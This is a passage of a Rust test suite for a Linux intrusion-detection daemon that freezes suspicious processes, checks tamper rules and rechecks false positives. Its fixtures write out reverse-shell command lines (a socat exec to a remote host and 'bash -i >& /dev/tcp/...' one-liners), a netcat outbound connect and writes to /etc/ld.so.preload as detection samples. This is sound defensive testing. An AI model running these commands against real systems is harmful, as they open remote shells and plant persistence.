            assert!(guarded.iter().all(|g| g.2 == 1.0), "{}", f.label.file);
            println!("{}: {got:?}", f.label.file);
        }
    }

    /// Every freeze before the model (built-in guards, freezing profile rules, the tamper
    /// rule) goes up with score >= 0.8, where the control plane offers no thaw.
    #[test]
    fn guard_and_rule_freezes_score_at_least_0_8() {
        let preload = event(
            "app.service",
            &["bash", "systemd"],
            "tee",
            EventKind::Open {
                path: "/etc/ld.so.preload".into(),
                write: true,
            },
        );
        let rev = event(
            "nginx.service",
            &["nginx", "systemd"],
            "socat",
            EventKind::Exec {
                filename: "/usr/bin/socat".into(),
                argv: vec![
                    "socat".into(),
                    "tcp:203.0.113.9:443".into(),
                    "exec:/bin/bash,pty,stderr".into(),
                ],
            },
        );
        let mut rule = tamper_rule();
        rule.name = "no_exec_from_tmp".into();
        rule.kind = "suspicious_exec".into();
        let tmp = event(
            "harness-svc.service",
            &["systemd"],
            "harness-sleep",
            EventKind::Exec {
                filename: "/tmp/harness-sleep".into(),
                argv: vec!["/tmp/harness-sleep".into(), "600".into()],
            },
        );
        let nyrend = event(
            "app.service",
            &["bash"],
            "cp",
            EventKind::Open {
                path: "/etc/nyren/profile.toml".into(),
                write: true,
            },
        );
        let out = out();
        for (ev, custom, rule) in [
            (preload, None, "preload_write"),
            (rev, None, "reverse_shell_shape"),
            (tmp, Some(rule), "no_exec_from_tmp"),
            (
                nyrend.clone(),
                tamper(&nyrend).then(tamper_rule),
                "nyrend_tamper",
            ),
        ] {
            let (c, guard) = decided(ev, custom).unwrap();
            assert!(guard && c.rule == rule, "{rule}: {} guard={guard}", c.rule);
            out.anomaly(
                &c,
                "inc",
                true,
                &[],
                &format!("rule:{}", c.rule),
                (None, None),
            );
            let sent = out.sink.as_ref().unwrap().lock().unwrap();
            let Some(EventBody::AnomalyDetected(a)) = sent.last().map(|e| e.body.clone()) else {
                panic!("no anomaly_detected")
            };
            assert!(a.score >= 0.8, "{rule}: score {}", a.score);
        }
    }

    /// `thawable` on the wire: false for the built-in guards, the human-only candidate rules
    /// and freezing profile rules (unless the owner allows it); absent on everything else.
    #[test]
    fn thawable_marks_guard_and_rule_freezes() {
        let preload = event(
            "app.service",
            &["bash", "systemd"],
            "tee",
            EventKind::Open {
                path: "/etc/ld.so.preload".into(),
                write: true,
            },
        );
        let rev = event(
            "nginx.service",
            &["nginx", "systemd"],
            "sh",
            sh(&["sh", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"]),
        );
        let nyrend = event(
            "app.service",
            &["bash"],
            "cp",
            EventKind::Open {
                path: "/etc/nyren/profile.toml".into(),
                write: true,
            },
        );
        let tmp = event(
            "harness-svc.service",
            &["systemd"],
            "harness-sleep",
            EventKind::Exec {
                filename: "/tmp/harness-sleep".into(),
                argv: vec!["/tmp/harness-sleep".into(), "600".into()],
            },
        );
        let rule = |thawable: bool| crate::profile::Rule {
            name: "no_exec_from_tmp".into(),
            kind: "suspicious_exec".into(),
            thawable,
            ..tamper_rule()
        };
        // Candidates for the model: a reverse shell typed in an ssh session, nc connecting out.
        let session = &["bash", "sshd-session", "sshd", "systemd"][..];
        let cmdline = event(
            "session-3.scope",
            session,
            "bash",
            sh(&["bash", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"]),
        );
        let mut nc = event(
            "session-3.scope",
            session,
            "nc",
            EventKind::Connect {
                proto: nyren_detect::Proto::Tcp,
                dst: "203.0.113.50:4444".parse().unwrap(),
            },
        );
        nc.proc.exe = "/usr/bin/nc".into();
        let web_shell = event(
            "nginx.service",
            &["nginx", "systemd"],
            "sh",
            sh(&[
                "/bin/sh",
                "-c",
                "cat /var/lib/nyren-e2e/decoy >/dev/null; sleep 600",
            ]),
        );
        let out = out();
        for (ev, custom, rule, guard, want) in [
            (preload, None, "preload_write", true, Some(false)),
            (rev, None, "reverse_shell_shape", true, Some(false)),
            (
                nyrend.clone(),
                tamper(&nyrend).then(tamper_rule),
                "nyrend_tamper",
                true,
                Some(false),
            ),
            (
                tmp.clone(),
                Some(rule(false)),
                "no_exec_from_tmp",
                true,
                Some(false),
            ),
            (tmp, Some(rule(true)), "no_exec_from_tmp", true, Some(true)),
            (cmdline, None, "reverse_shell_cmdline", false, Some(false)),
            (nc, None, "netcat_connect", false, Some(false)),
            (web_shell, None, "service_spawned_shell", false, None),
        ] {
            let (c, g) = decided(ev, custom.clone()).unwrap();
            let thawable = decide::thawable(&c, custom.as_ref());
            assert_eq!((c.rule.as_str(), g, thawable), (rule, guard, want));
            // The model path has no freezing rule: it takes the candidate rule's.
            if !g {
                assert_eq!(decide::thawable(&c, None), want, "{rule}");
            }
            out.anomaly(&c, "inc", true, &[], "x", (None, thawable));
            out.contained(&c, "inc", Vec::new(), None, thawable);
            let sent = out.sink.as_ref().unwrap().lock().unwrap();
            for e in &sent[sent.len() - 2..] {
                let data = &serde_json::to_value(e).unwrap()["data"];
                match want {
                    Some(t) => assert_eq!(data["thawable"], serde_json::json!(t), "{rule}"),
                    None => assert!(data.get("thawable").is_none(), "{rule}: {data}"),
                }
            }
        }
    }

    /// A malicious verdict on a unit named like a core one but placed outside the packaged
    /// unit directories goes on to the freeze; the real, packaged unit is only reported.
    #[test]
    fn fake_core_unit_is_not_protected() {
        let out = out();
        let profile = Profile::strict();
        let fragment = |u: &str| {
            Some(match u {
                "systemd-netcheck.service" => "/dev/shm/systemd-netcheck.service".to_owned(),
                "systemd-timesyncd.service" => {
                    "/etc/systemd/system/systemd-timesyncd.service".to_owned()
                }
                u => format!("/usr/lib/systemd/system/{u}"),
            })
        };
        let classify = |c: &mut Candidate| {
            let unit = c.target.unit.clone().unwrap();
            match profile.core_unit([unit.as_str()].into_iter(), fragment) {
                Core::Unit(u) => {
                    out.core.lock().unwrap().insert(c.target.pid, u);
                }
                Core::Unpackaged(why) => c.reason = format!("{}; {why}", c.reason),
                Core::No => {}
            }
        };
        let verdict = Action {
            action: "model_verdict".into(),
            target: "malicious".into(),
            ok: true,
            ts: now(),
        };
        for unit in ["systemd-netcheck.service", "systemd-timesyncd.service"] {
            let mut c = candidate(5000);
            c.target.unit = Some(unit.into());
            classify(&mut c);
            assert!(
                !out.core_not_frozen(&mut c, Some(verdict.clone())),
                "{unit} must go on to the freeze"
            );
        }
        let mut c = candidate(5001);
        c.target.unit = Some("systemd-timesyncd.service".into());
        classify(&mut c);
        assert!(c.reason.contains("named like a core unit but its unit file is /etc/systemd/system/systemd-timesyncd.service: judged"), "{}", c.reason);

        let mut c = candidate(5002);
        c.target.unit = Some("systemd-resolved.service".into());
        classify(&mut c);
        assert!(
            out.core_not_frozen(&mut c, Some(verdict)),
            "packaged core unit is reported"
        );
        let sent = out.sink.as_ref().unwrap().lock().unwrap();
        let Some(EventBody::AnomalyDetected(a)) = sent.last().map(|e| e.body.clone()) else {
            panic!("no anomaly_detected")
        };
        assert!(!a.frozen);
    }

    struct Failing;

    impl Judge for Failing {
        fn name(&self) -> &str {
            "failing"
        }
        fn threshold(&self) -> f64 {
            0.9
        }
        fn score(&mut self, _: &str) -> Result<f64, Error> {
            Err("down".into())
        }
        fn summarize(&mut self, _: &str) -> Result<String, Error> {
            Ok(String::new())
        }
    }

    fn unit_target() -> Target {
        Target {
            pid: Some(4242),
            comm: Some("harness-sleep".into()),
            unit: Some("harness-svc.service".into()),
            start: None,
        }
    }

    fn related(out: &Out) -> usize {
        out.sink
            .as_ref()
            .unwrap()
            .lock()
            .unwrap()
            .iter()
            .filter(|e| matches!(&e.body, EventBody::Contained(c) if c.action == "related"))
            .count()
    }

    /// Several incidents in one unit whose freeze ended (killed, thawed), was refused, or
    /// whose unit was recreated: the next candidate in that unit opens a new incident.
    #[test]
    fn finished_incident_does_not_swallow_later_candidates() {
        let root = std::env::temp_dir().join(format!("nyrend-stall-{}", std::process::id()));
        let dir = root.join("system.slice/harness-svc.service");
        fs::create_dir_all(&dir).unwrap();
        let out = out_at(&root);
        let tree = "unit:harness-svc.service";

        // Frozen: a later candidate in the unit is attached.
        fs::write(dir.join("cgroup.freeze"), "1").unwrap();
        out.open(tree, "inc-1", &unit_target(), true);
        assert!(out.enter(candidate(5001)).is_none());
        assert_eq!(related(&out), 1);

        // Killed or thawed outside our bookkeeping: no longer frozen, a new incident.
        fs::write(dir.join("cgroup.freeze"), "0").unwrap();
        assert!(out.enter(candidate(5002)).is_some());
        out.trees.lock().unwrap().clear();

        // The freeze failed: nothing to attach to.
        fs::write(dir.join("cgroup.freeze"), "1").unwrap();
        out.open(tree, "inc-2", &unit_target(), false);
        assert!(out.open_incident(tree).is_none());
        assert!(out.enter(candidate(5003)).is_some());
        out.trees.lock().unwrap().clear();

        // The unit was stopped and started again: a new cgroup, frozen or not.
        out.open(tree, "inc-3", &unit_target(), true);
        fs::rename(&dir, root.join("old")).unwrap();
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("cgroup.freeze"), "1").unwrap();
        assert!(out.enter(candidate(5004)).is_some());
        out.trees.lock().unwrap().clear();

        // A pid freeze whose process exited.
        let gone = Target {
            pid: Some(i32::MAX - 1),
            comm: Some("cat".into()),
            unit: None,
            start: None,
        };
        out.open("pid:77", "inc-4", &gone, true);
        assert!(out.open_incident("pid:77").is_none());

        assert_eq!(related(&out), 1);
        fs::remove_dir_all(&root).unwrap();
    }

    /// A pid-only candidate (no unit) whose tree key is `root`.
    fn pid_candidate(pid: u32, root: &str, start: Option<u64>) -> Candidate {
        let mut c = candidate(pid);
        c.target.comm = "sleep".into();
        c.target.unit = None;
        c.target.start = start;
        c.window.root = root.into();
        c
    }

    /// A pid-only incident that holds the primary must hold a later related process on ITS OWN
    /// pid — not resume it — and a thaw of the incident must then resume every held pid. On the
    /// unfixed daemon the sibling was resumed (left running, unjudged); this asserts it is held.
    #[test]
    fn a_related_process_in_pid_mode_is_held_then_thawed_with_the_incident() {
        let mut primary = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let mut sibling = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let (pp, sp) = (primary.id(), sibling.id());
        let pstart = crate::enrich::proc_start(pp);
        let sstart = crate::enrich::proc_start(sp);
        let out = out();
        let root = "pid:1234";
        let ptarget = Target {
            pid: Some(pp as i32),
            comm: Some("sleep".into()),
            unit: None,
            start: pstart,
        };
        // Freeze the primary in the shared executor, then open its pid-only incident.
        out.contain
            .lock()
            .unwrap()
            .freeze("inc-sib", &ptarget)
            .unwrap();
        out.open(root, "inc-sib", &ptarget, true);
        // SIGSTOP delivery is asynchronous: wait for the primary to actually be stopped, so the
        // incident reads as live (frozen) when the related process arrives.
        let deadline0 = std::time::Instant::now() + Duration::from_secs(2);
        while !stopped(pp) && std::time::Instant::now() < deadline0 {
            std::thread::sleep(Duration::from_millis(20));
        }
        assert!(
            stopped(pp),
            "primary must be stopped before the sibling arrives"
        );

        // A related process arrives: absorbed, and held on its own pid.
        assert!(out.enter(pid_candidate(sp, root, sstart)).is_none());
        assert_eq!(related(&out), 1);
        // SIGSTOP delivery is asynchronous: wait briefly for the stop to land.
        let deadline = std::time::Instant::now() + Duration::from_secs(2);
        while !stopped(sp) && std::time::Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(20));
        }
        assert!(
            stopped(sp),
            "the related process must be held, not left running"
        );
        // Recorded on the incident so tamper re-assert covers it.
        match out.trees.lock().unwrap().get(root) {
            Some(Tree::Open(i)) => assert!(
                matches!(&i.held, Held::Pid(pids) if pids.iter().any(|(p, _)| *p == sp)),
                "sibling pid not recorded on the incident",
            ),
            _ => panic!("incident gone"),
        }

        // Thawing the incident resumes both held pids.
        out.contain
            .lock()
            .unwrap()
            .act("inc-sib", nyren_uplink::Verdict::Thaw, None)
            .unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(2);
        while (stopped(pp) || stopped(sp)) && std::time::Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(20));
        }
        assert!(!stopped(pp) && !stopped(sp), "thaw must resume both pids");
        let _ = primary.kill();
        let _ = sibling.kill();
        let _ = primary.wait();
        let _ = sibling.wait();
    }

    /// A held unit whose freeze someone wrote back to 0 is re-frozen on the second tick that
    /// sees it, counted and reported; one the uplink no longer holds (thawed by a verdict) is not.
    /// A stopped pid seen running again is re-stopped only while it holds the process that was
    /// frozen: once that exited and the pid went to another, its start time differs.
    #[test]
    fn a_resumed_pid_is_reasserted_only_while_it_is_the_same_process() {
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        let start = crate::enrich::proc_start(pid);
        assert!(start.is_some());
        let held = |start| {
            let t = Target {
                pid: Some(pid as i32),
                comm: Some("sleep".into()),
                unit: None,
                start,
            };
            Incident::new("inc", &t, true, Path::new("/sys/fs/cgroup"))
        };
        let same = held(start).undone();
        let reused = held(start.map(|s| s + 1)).undone();
        let _ = child.kill();
        let _ = child.wait();
        assert_eq!(same, Some(Undone::Resumed(pid)));
        assert_eq!(reused, None);
    }

    #[test]
    fn undone_freeze_is_reasserted_and_reported() {
        let root = std::env::temp_dir().join(format!("nyrend-undone-{}", std::process::id()));
        let dir = root.join("system.slice/harness-svc.service");
        fs::create_dir_all(&dir).unwrap();
        let out = out_at(&root);
        // Start thawed so the executor freeze actually writes "1" and records the hold (a knob
        // already reading "1" would be treated as "frozen, not by us" and nothing held).
        fs::write(dir.join("cgroup.freeze"), "0").unwrap();
        let unit = Target {
            pid: None,
            comm: None,
            unit: Some("harness-svc.service".into()),
            start: None,
        };
        // Hold the incident in the executor: tamper re-assert only re-freezes an incident the
        // owner still holds (a control-plane Thaw clears the hold and stops re-assertion).
        out.contain.lock().unwrap().freeze("inc-1", &unit).unwrap();
        assert_eq!(fs::read_to_string(dir.join("cgroup.freeze")).unwrap(), "1");
        out.open("unit:harness-svc.service", "inc-1", &unit, true);

        out.reassert(false);
        assert_eq!(out.undone.load(Ordering::Relaxed), 0, "still frozen");

        fs::write(dir.join("cgroup.freeze"), "0").unwrap();
        out.reassert(false);
        assert_eq!(
            fs::read_to_string(dir.join("cgroup.freeze")).unwrap(),
            "0",
            "one tick is not enough"
        );
        out.reassert(false);
        assert_eq!(fs::read_to_string(dir.join("cgroup.freeze")).unwrap(), "1");
        assert_eq!(out.undone.load(Ordering::Relaxed), 1);
        assert_eq!(out.tamper.load(Ordering::Relaxed), 1);
        let sent = out.sink.as_ref().unwrap().lock().unwrap();
        let Some(EventBody::Contained(c)) = sent.last().map(|e| e.body.clone()) else {
            panic!("no contained event")
        };
        assert_eq!(c.action, "refreeze");
        assert_eq!(c.actor.as_deref(), Some("vm"));
        drop(sent);

        // The kill switch set: reported, not re-frozen.
        fs::write(dir.join("cgroup.freeze"), "0").unwrap();
        out.reassert(true);
        out.reassert(true);
        assert_eq!(fs::read_to_string(dir.join("cgroup.freeze")).unwrap(), "0");
        assert_eq!(out.undone.load(Ordering::Relaxed), 2);
        fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn tamper_reassert_skips_an_incident_the_executor_no_longer_holds() {
        // A control-plane Thaw landed in the reconcile gap: the executor no longer holds the
        // incident, but a tree is still open and the cgroup reads thawed. Tamper re-assert must
        // NOT re-stop it — the owner refuses because the incident is not held.
        let root = std::env::temp_dir().join(format!("nyrend-notheld-{}", std::process::id()));
        let dir = root.join("system.slice/thawed-svc.service");
        fs::create_dir_all(&dir).unwrap();
        let out = out_at(&root);
        fs::write(dir.join("cgroup.freeze"), "0").unwrap();
        let unit = Target {
            pid: None,
            comm: None,
            unit: Some("thawed-svc.service".into()),
            start: None,
        };
        // Tree open, but the executor does NOT hold inc-2 (it was thawed).
        out.open("unit:thawed-svc.service", "inc-2", &unit, true);
        out.reassert(false);
        out.reassert(false);
        // Nothing re-frozen.
        assert_eq!(
            fs::read_to_string(dir.join("cgroup.freeze")).unwrap(),
            "0",
            "a not-held incident must not be re-frozen"
        );
        let sent = out.sink.as_ref().unwrap().lock().unwrap();
        if let Some(EventBody::Contained(c)) = sent.last().map(|e| e.body.clone()) {
            assert_ne!(
                c.action, "refreeze",
                "a not-held incident must not report a refreeze"
            );
        }
        drop(sent);
        fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn kill_switch_is_reported_as_tamper() {
        let out = out();
        out.kill_switch_set();
        assert_eq!(out.tamper.load(Ordering::Relaxed), 1);
        let sent = out.sink.as_ref().unwrap().lock().unwrap();
        let Some(EventBody::AnomalyDetected(a)) = sent.last().map(|e| e.body.clone()) else {
            panic!("no anomaly_detected")
        };
        assert!(!a.frozen && a.detector == "rule:nyrend_tamper", "{a:?}");
    }

    #[test]
    fn writes_to_nyrens_own_files_are_tamper_whoever_writes() {
        for (path, comm, want) in [
            ("/etc/nyren/nyrend.env", "systemctl", true),
            ("/usr/local/bin/nyrend", "install", true),
            ("/var/lib/nyren/model.gguf", "cp", true),
            ("/etc/systemd/system/nyrend.service.d/x.conf", "tee", true),
            ("/etc/default/grub.d/99-nyren-lsm.cfg", "sed", true),
            ("/etc/hosts", "tee", false),
        ] {
            let ev = event(
                "app.service",
                &["bash"],
                comm,
                EventKind::Open {
                    path: path.into(),
                    write: true,
                },
            );
            assert_eq!(tamper(&ev), want, "{path} by {comm}");
        }
    }

    /// A model failure frees the tree: candidates that waited go on, and the next one
    /// is judged rather than kept waiting forever.
    #[tokio::test]
    async fn model_failure_releases_the_tree() {
        let out = out();
        let (q, _) = start_judge(
            || Some(Box::new(Failing)),
            out.clone(),
            Profile::strict(),
            false,
        )
        .unwrap();
        let first = out.enter(candidate(6001)).unwrap();
        assert!(out.enter(candidate(6002)).is_none());
        q.push(Job {
            c: first,
            guard: None,
        });
        for _ in 0..200 {
            if out.trees.lock().unwrap().is_empty() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        assert!(out.trees.lock().unwrap().is_empty());
        assert!(out.enter(candidate(6003)).is_some());
    }

    /// The control plane's thaw logic parses this text: it must stay byte-identical.
    #[test]
    fn model_verdict_format_is_pinned() {
        let v = |p, summary: Option<&str>| {
            let a = verdict_action("granite", p, 0.9, 412, summary.map(str::to_owned));
            (a.action, a.target, a.ok)
        };
        assert_eq!(
            v(0.12, None),
            (
                "model_verdict".into(),
                "granite 0.12 < 0.90 in 412 ms: benign".into(),
                false
            )
        );
        assert_eq!(
            v(0.12, Some("a cron job; nothing odd")),
            (
                "model_verdict".into(),
                "granite 0.12 < 0.90 in 412 ms: benign; a cron job; nothing odd".into(),
                false
            )
        );
        assert_eq!(
            v(0.97, None),
            (
                "model_verdict".into(),
                "granite 0.97 >= 0.90 in 412 ms: malicious".into(),
                true
            )
        );
        assert_eq!(
            v(0.97, Some("a shell reads a key")),
            (
                "model_verdict".into(),
                "granite 0.97 >= 0.90 in 412 ms: malicious; a shell reads a key".into(),
                true
            )
        );
    }

    /// Dry-run freezes nothing: an incident still takes later candidates in its tree (no
    /// double report) while its target lives or within the window, then the next one opens
    /// a new incident.
    #[test]
    fn dry_run_incident_is_bounded() {
        let mut o = Arc::into_inner(out()).unwrap();
        o.dry_run = true;
        let out = o;
        let tree = "unit:harness-svc.service";
        let me = Target {
            pid: Some(std::process::id() as i32),
            comm: Some("nyrend".into()),
            unit: Some("harness-svc.service".into()),
            start: None,
        };
        out.open(tree, "inc-1", &me, false);
        assert!(
            out.enter(candidate(7001)).is_none(),
            "alive target: attached"
        );
        assert_eq!(related(&out), 1);

        let gone = Target {
            pid: Some(i32::MAX - 1),
            ..me
        };
        out.open(tree, "inc-2", &gone, false);
        assert!(
            out.enter(candidate(7002)).is_none(),
            "within the window: attached"
        );
        if let Some(Tree::Open(i)) = out.trees.lock().unwrap().get(tree) {
            i.last.set(std::time::Instant::now() - DRY_RUN_WINDOW);
        }
        assert!(
            out.enter(candidate(7003)).is_some(),
            "target gone, window over: new incident"
        );
        assert_eq!(related(&out), 2);
    }

    /// The sent events once there are `n` (or after 2 s), driving the runtime meanwhile.
    async fn wait_events(out: &Out, n: usize) -> Vec<NyrenEvent> {
        for _ in 0..200 {
            let sent = out.sink.as_ref().unwrap().lock().unwrap().clone();
            if sent.len() >= n {
                return sent;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        out.sink.as_ref().unwrap().lock().unwrap().clone()
    }

    /// A model-path candidate (no guard) for a real `sleep` child.
    fn model_job(out: &Arc<Out>, pid: u32) {
        let (q, _) = start_judge(
            || Some(Box::new(Fixed(0.95))),
            out.clone(),
            Profile::strict(),
            false,
        )
        .unwrap();
        let mut c = candidate(pid);
        c.decision = Decision::Ambiguous;
        c.rule = "service_spawned_shell".into();
        c.target.comm = "sleep".into();
        c.target.unit = None;
        c.window.root = format!("pid:{pid}");
        q.push(Job { c, guard: None });
    }

    fn stopped(pid: u32) -> bool {
        fs::read_to_string(format!("/proc/{pid}/stat"))
            .is_ok_and(|s| s.rsplit_once(") ").is_some_and(|(_, r)| r.starts_with('T')))
    }

    /// Advisory mode: a candidate only the model calls malicious is reported, not frozen.
    #[tokio::test]
    async fn advisory_mode_reports_not_frozen() {
        let mut o = Arc::into_inner(out()).unwrap();
        o.mode = decide::Mode::Advisory;
        let out = Arc::new(o);
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        model_job(&out, pid);
        let sent = wait_events(&out, 1).await;
        let Some(EventBody::AnomalyDetected(a)) = sent.first().map(|e| e.body.clone()) else {
            panic!("no anomaly_detected: {sent:?}")
        };
        assert!(!a.frozen);
        assert!(a.reason.contains("the model is advisory"), "{}", a.reason);
        let actions = a.trace.unwrap().actions;
        let v = actions
            .iter()
            .find(|x| x.action == "model_verdict")
            .unwrap();
        assert!(v.ok && v.target.ends_with(": malicious"), "{v:?}");
        tokio::time::sleep(Duration::from_millis(200)).await;
        let sent = out.sink.as_ref().unwrap().lock().unwrap().clone();
        assert!(
            !sent
                .iter()
                .any(|e| matches!(e.body, EventBody::Contained(_))),
            "no contained in advisory mode: {sent:?}"
        );
        assert!(!stopped(pid), "not stopped");
        let _ = child.kill();
        let _ = child.wait();
    }

    /// Default (rules-then-model): the model's verdict at or above the threshold freezes.
    #[tokio::test]
    async fn model_freezes_by_default() {
        let out = out();
        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .unwrap();
        let pid = child.id();
        model_job(&out, pid);
        let sent = wait_events(&out, 1).await;
        let Some(EventBody::AnomalyDetected(a)) = sent.first().map(|e| e.body.clone()) else {
            panic!("no anomaly_detected: {sent:?}")
        };
        assert!(a.frozen, "{}", a.reason);
        assert!(!a.reason.contains("advisory"), "{}", a.reason);
        assert!(stopped(pid));
        let _ = child.kill();
        let _ = child.wait();
    }

    /// A rule or guard in a tree with an open advisory incident is not absorbed by it.
    #[test]
    fn advisory_incident_does_not_absorb_a_guard() {
        let out = out();
        let tree = "unit:harness-svc.service";
        let me = Target {
            pid: Some(std::process::id() as i32),
            comm: Some("nyrend".into()),
            unit: Some("harness-svc.service".into()),
            start: None,
        };
        out.open(tree, "inc-1", &me, false);
        if let Some(Tree::Open(i)) = out.trees.lock().unwrap().get_mut(tree) {
            i.advisory = true;
        }
        assert!(out.advisory(tree));
        assert!(
            out.enter(candidate(7101)).is_none(),
            "a model-path candidate attaches"
        );
        out.open(tree, "inc-2", &me, false);
        assert!(!out.advisory(tree), "a plain incident is not advisory");
    }

    /// The check on, the control plane unreachable (attempts wait for the link).
    fn fp_out() -> Arc<Out> {
        let uplink = Uplink::start(
            nyren_uplink::Config::new("127.0.0.1:1"),
            Arc::new(Mutex::new(CrateContain::default())),
        );
        let fp = fpcheck::FpCfg::new(&Profile::strict());
        Arc::new(out_with("/nonexistent", Some(uplink), Some(fp)))
    }

    fn frozen(
        path: &'static str,
        c: Candidate,
        rule: Option<crate::profile::Rule>,
    ) -> fpcheck::Frozen {
        fpcheck::Frozen {
            path,
            rule,
            inc: "inc-1".into(),
            thawable: decide::thawable(&c, None),
            c,
            model: "m".into(),
            score: 0.99,
            threshold: 0.5,
            prior: 0.5,
            frozen_ns: mono_ns(),
            fingerprint: None,
        }
    }

    fn outcome(verdict: &str, thawed: bool, blocked: Option<&str>) -> nyren_proto::FpCheckOutcome {
        nyren_proto::FpCheckOutcome {
            verdict: verdict.into(),
            confidence: Some(0.97),
            model: "m".into(),
            thawed,
            blocked: blocked.map(Into::into),
            freeze_to_answer_ms: None,
            answer_to_thaw_ms: None,
            freeze_to_thaw_ms: None,
            attempts: Some(1),
            prior: None,
        }
    }

    fn fp_rule(validate: bool) -> crate::profile::Rule {
        toml::from_str(&format!(
            "name = \"no_exec_from_tmp\"\nevent = \"exec\"\npath_prefix = [\"/tmp/\"]\naction = \"freeze\"\nvalidate = {validate}"
        ))
        .unwrap()
    }

    /// The `fp_check` outcomes sent: blocked reason and attempts.
    fn fp_reports(out: &Out) -> Vec<(Option<String>, Option<u32>, Option<bool>)> {
        out.sink
            .as_ref()
            .unwrap()
            .lock()
            .unwrap()
            .iter()
            .filter_map(|e| match &e.body {
                EventBody::Contained(c) => c
                    .fp_check
                    .as_ref()
                    .map(|f| (f.blocked.clone(), f.attempts, c.validated)),
                _ => None,
            })
            .collect()
    }

    fn model_candidate(pid: u32) -> Candidate {
        let mut c = candidate(pid);
        c.decision = Decision::Ambiguous;
        c.kind = Kind::Anomaly;
        c.rule = "first_seen_write".into();
        c
    }

    /// A freeze of a target the check thawed within the window gets `refreeze_checks` further
    /// checks, then none (`refrozen`).
    #[tokio::test]
    async fn refrozen_after_a_thaw_is_checked_again_then_reports_why() {
        let out = fp_out();
        let c = model_candidate(4242);
        let key = nyren_detect::fpcheck::Rearm::key(&c);
        let cfg = out.fp.as_ref().unwrap();
        let f = frozen("model", c.clone(), None);
        fpcheck::remember(
            cfg,
            &f,
            &key,
            &outcome("false_positive", true, None),
            Some("restart"),
        );
        let rt = tokio::runtime::Handle::current();
        for _ in 0..3 {
            fpcheck::start(&out, &rt, frozen("model", c.clone(), None));
            assert!(fp_reports(&out).is_empty());
        }
        fpcheck::start(&out, &rt, frozen("model", c, None));
        assert_eq!(
            fp_reports(&out),
            vec![(Some("refrozen".into()), Some(0), None)]
        );
    }

    /// A rate-limit refusal judges nothing: the memory stays. A malicious verdict or a hard
    /// indicator clears it: the next freeze is a first check.
    #[tokio::test]
    async fn memory_survives_a_rate_limit_and_goes_on_a_bad_judgement() {
        let out = fp_out();
        let c = model_candidate(4250);
        let key = nyren_detect::fpcheck::Rearm::key(&c);
        let cfg = out.fp.as_ref().unwrap();
        let f = frozen("model", c, None);
        let now = std::time::Instant::now();
        let thaws = |cfg: &fpcheck::FpCfg| cfg.rearm.lock().unwrap().thaws(&key, now).len();
        fpcheck::remember(cfg, &f, &key, &outcome("false_positive", true, None), None);
        assert_eq!(thaws(cfg), 1);
        let limited = outcome("unclear", false, Some("not_approved:rate_limited"));
        fpcheck::remember(cfg, &f, &key, &limited, None);
        assert_eq!(thaws(cfg), 1);
        assert!(matches!(
            cfg.rearm.lock().unwrap().recheck(&key, now, 3),
            nyren_detect::fpcheck::Recheck::Further(p) if p.len() == 2 && !p[1].thawed
        ));
        let bad = outcome(
            "likely_malicious",
            false,
            Some("not_approved:verdict_likely_malicious"),
        );
        fpcheck::remember(cfg, &f, &key, &bad, None);
        assert_eq!(thaws(cfg), 0);
        fpcheck::remember(cfg, &f, &key, &outcome("false_positive", true, None), None);
        fpcheck::remember(
            cfg,
            &f,
            &key,
            &outcome("false_positive", false, Some("hard_indicator:egress")),
            None,
        );
        assert_eq!(thaws(cfg), 0);
    }

    /// A refusal is reported with its reason, also when it carries no verdict.
    #[test]
    fn refusal_reason_is_reported() {
        let b = |l: &str, r: Option<&str>, e: bool| fpcheck::blocked(l.into(), r, e);
        assert_eq!(
            b("unclear", Some("rate_limited"), false),
            "not_approved:rate_limited"
        );
        assert_eq!(
            b("not_approved", Some("triage_started"), false),
            "not_approved:triage_started"
        );
        assert_eq!(
            b("unclear", Some("verdict_likely_malicious"), false),
            "not_approved:verdict_likely_malicious"
        );
        assert_eq!(b("unclear", None, true), "error");
        assert_eq!(b("low_confidence", None, false), "low_confidence");
        assert_eq!(b("hard_indicator:x", None, false), "hard_indicator:x");
    }

    /// A rule freeze thawed as a false positive makes its exact fingerprint go to the model;
    /// a model-path thaw or the setting off does not.
    #[tokio::test]
    async fn rule_thaw_exempts_its_exact_fingerprint() {
        let out = fp_out();
        let c = model_candidate(4251);
        let key = nyren_detect::fpcheck::Rearm::key(&c);
        let cfg = out.fp.as_ref().unwrap();
        let now = std::time::Instant::now();
        let mut f = frozen("rule", c.clone(), Some(fp_rule(true)));
        f.fingerprint = Some("fp-a".into());
        fpcheck::remember(
            cfg,
            &f,
            &key,
            &outcome("false_positive", false, Some("low_confidence")),
            None,
        );
        assert!(!cfg.rearm.lock().unwrap().exempted("fp-a", now));
        fpcheck::remember(cfg, &f, &key, &outcome("false_positive", true, None), None);
        assert!(cfg.rearm.lock().unwrap().exempted("fp-a", now));
        assert!(!cfg.rearm.lock().unwrap().exempted("fp-b", now));
        let mut off = Profile::strict();
        off.fp_check.rule_recurrence = nyren_detect::fpcheck::Mode::Off;
        let cfg = fpcheck::FpCfg::new(&off);
        fpcheck::remember(&cfg, &f, &key, &outcome("false_positive", true, None), None);
        assert!(!cfg.rearm.lock().unwrap().exempted("fp-a", now));
    }

    /// An eligible model-path freeze sends the check: nothing reported until it is answered.
    #[tokio::test]
    async fn eligible_freeze_sends_the_check() {
        let out = fp_out();
        fpcheck::start(
            &out,
            &tokio::runtime::Handle::current(),
            frozen("model", model_candidate(4243), None),
        );
        assert!(fp_reports(&out).is_empty());
    }

    #[tokio::test]
    async fn model_path_not_thawable_reports_why() {
        let out = fp_out();
        let mut c = model_candidate(4244);
        c.rule = "reverse_shell_cmdline".into();
